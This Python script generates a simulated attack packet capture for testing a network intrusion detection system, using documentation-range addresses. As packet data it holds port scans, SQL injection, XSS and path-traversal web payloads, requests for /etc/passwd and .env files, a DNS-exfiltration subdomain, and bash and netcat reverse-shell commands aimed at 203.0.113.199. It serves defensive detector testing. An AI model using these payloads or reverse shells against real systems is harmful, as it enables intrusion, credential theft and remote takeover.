"""
Generate a multi-stage simulated attack PCAP for testing the CodeAlpha NIDS.

Uses only RFC 1918 lab addresses (192.168.10.x) and RFC 5737 documentation
attacker IPs (198.51.100.x, 203.0.113.x). Safe for offline educational labs.
"""

from __future__ import annotations

import socket
import struct
import time
from pathlib import Path

from packet_codec import LINKTYPE_ETHERNET, PcapWriter


def _mac(addr: str) -> bytes:
    return bytes(int(p, 16) for p in addr.split(":"))


def _eth(src: str, dst: str, etype: int, payload: bytes) -> bytes:
    return struct.pack("!6s6sH", _mac(dst), _mac(src), etype) + payload


def _ipv4(src: str, dst: str, proto: int, payload: bytes) -> bytes:
    return (
        struct.pack(
            "!BBHHHBBH4s4s",
            0x45,
            0,
            20 + len(payload),
            0x2000,
            0,
            64,
            proto,
            0,
            socket.inet_aton(src),
            socket.inet_aton(dst),
        )
        + payload
    )


def _tcp(sport: int, dport: int, flags: int, payload: bytes = b"") -> bytes:
    return struct.pack("!HHLLBBHHH", sport, dport, 1000, 0, 0x50, flags, 64240, 0, 0) + payload


def _udp(sport: int, dport: int, payload: bytes) -> bytes:
    return struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload


def _icmp(icmp_type: int) -> bytes:
    return struct.pack("!BBHHH", icmp_type, 0, 0, 0x0101, 1) + b"ping"


def _dns_query(domain: str) -> bytes:
    encoded = b""
    for label in domain.split("."):
        b = label.encode("ascii")
        encoded += bytes([len(b)]) + b
    encoded += b"\x00"
    return struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + encoded + struct.pack("!HH", 1, 1)


def build_attack_frames() -> list[tuple[float, bytes]]:
    t = time.time() - 120.0
    frames: list[tuple[float, bytes]] = []
    smac, dmac = "00:1a:2b:3c:4d:fe", "00:1a:2b:3c:4d:50"
    web_server = "192.168.10.50"
    dns_server = "192.168.10.53"

    attacker_scan = "198.51.100.44"
    attacker_web = "203.0.113.77"
    attacker_brute = "198.51.100.88"
    attacker_c2 = "203.0.113.199"
    normal_client = "192.168.10.25"

    FIN, SYN, PSH, ACK, URG = 0x01, 0x02, 0x08, 0x10, 0x20

    def add(raw: bytes, dt: float = 0.8) -> None:
        nonlocal t
        t += dt
        frames.append((t, raw))

    # 1. Normal baseline traffic
    for i in range(4):
        add(_eth(smac, dmac, 0x0800, _ipv4(normal_client, web_server, 6, _tcp(51000 + i, 80, PSH | ACK, b"GET /home HTTP/1.1\r\nHost: portal.local\r\n\r\n"))), 1.2)
    add(_eth(smac, dmac, 0x0800, _ipv4(normal_client, dns_server, 17, _udp(53001, 53, _dns_query("portal.local")))), 1.0)

    # 2. ICMP reconnaissance ping sweep
    for host_octet in (10, 20, 50):
        add(_eth(smac, dmac, 0x0800, _ipv4(attacker_scan, f"192.168.10.{host_octet}", 1, _icmp(8))), 0.3)

    # 3. SYN port scan (triggers stateful behavioral detector!)
    for port in (21, 22, 23, 25, 80, 110, 139, 443, 445, 3306, 3389, 8080):
        add(_eth(smac, dmac, 0x0800, _ipv4(attacker_scan, web_server, 6, _tcp(44000 + port, port, SYN))), 0.15)

    # 4. Stealth TCP XMAS and NULL scans
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_scan, web_server, 6, _tcp(45001, 80, FIN | PSH | URG))), 0.4)
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_scan, web_server, 6, _tcp(45002, 443, 0))), 0.4)

    # 5. Automated scanners (Nmap NSE, Nikto, SQLMap)
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_scan, web_server, 6, _tcp(46001, 80, PSH | ACK, b"GET / HTTP/1.1\r\nUser-Agent: Nmap Scripting Engine\r\n\r\n"))), 1.0)
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_web, web_server, 6, _tcp(46002, 80, PSH | ACK, b"GET /admin HTTP/1.1\r\nUser-Agent: Nikto/2.5.0\r\n\r\n"))), 1.0)
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_web, web_server, 6, _tcp(46003, 80, PSH | ACK, b"GET /search?q=1 HTTP/1.1\r\nUser-Agent: sqlmap/1.8\r\n\r\n"))), 1.0)

    # 6. Web Application Exploits (SQLi, XSS, Traversal, Sensitive files)
    web_payloads = [
        b"GET /items?id=1 UNION SELECT username,password FROM users HTTP/1.1\r\nHost: portal.local\r\n\r\n",
        b"POST /login HTTP/1.1\r\nHost: portal.local\r\n\r\nuser=admin' OR 1=1 --",
        b"GET /search?q=<script>alert('xss')</script> HTTP/1.1\r\nHost: portal.local\r\n\r\n",
        b"GET /download?file=../../config/db.ini HTTP/1.1\r\nHost: portal.local\r\n\r\n",
        b"GET /.env HTTP/1.1\r\nHost: portal.local\r\n\r\n",
        b"GET /view?path=/etc/passwd HTTP/1.1\r\nHost: portal.local\r\n\r\n",
    ]
    for idx, payload in enumerate(web_payloads):
        add(_eth(smac, dmac, 0x0800, _ipv4(attacker_web, web_server, 6, _tcp(47000 + idx, 80, PSH | ACK, payload))), 1.5)

    # 7. SSH brute force (triggers signature + stateful brute force detector!)
    for attempt in range(7):
        add(_eth(smac, dmac, 0x0800, _ipv4(attacker_brute, web_server, 6, _tcp(52000 + attempt, 22, PSH | ACK, b"SSH-2.0-libssh_0.10.5\r\n"))), 0.4)

    # 8. Suspicious DNS tunneling (very long high-entropy subdomain)
    long_sub = "a7f9c2e8b1d40f3a9e8c7b6a5d4e3f2a1b0c9d8e7f6a5b4c3d2e1f0.exfil.lab-domain.example"
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_c2, dns_server, 17, _udp(55012, 53, _dns_query(long_sub)))), 1.2)

    # 9. Reverse shell / C2 indicators
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_c2, web_server, 6, _tcp(49001, 4444, PSH | ACK, b"cmd=/bin/bash -i >& /dev/tcp/203.0.113.199/4444 0>&1"))), 1.5)
    add(_eth(smac, dmac, 0x0800, _ipv4(attacker_c2, web_server, 6, _tcp(49002, 4444, PSH | ACK, b"nc -e /bin/sh 203.0.113.199 4444"))), 1.2)

    return frames


def generate_attack_pcap(path: str | Path) -> Path:
    out = Path(path)
    frames = build_attack_frames()
    with PcapWriter(out, linktype=LINKTYPE_ETHERNET) as writer:
        for ts, raw in frames:
            writer.write(raw, timestamp=ts)
    return out


if __name__ == "__main__":
    p = generate_attack_pcap(Path(__file__).parent / "samples" / "attack_traffic.pcap")
    print(f"Generated attack simulation PCAP: {p}")
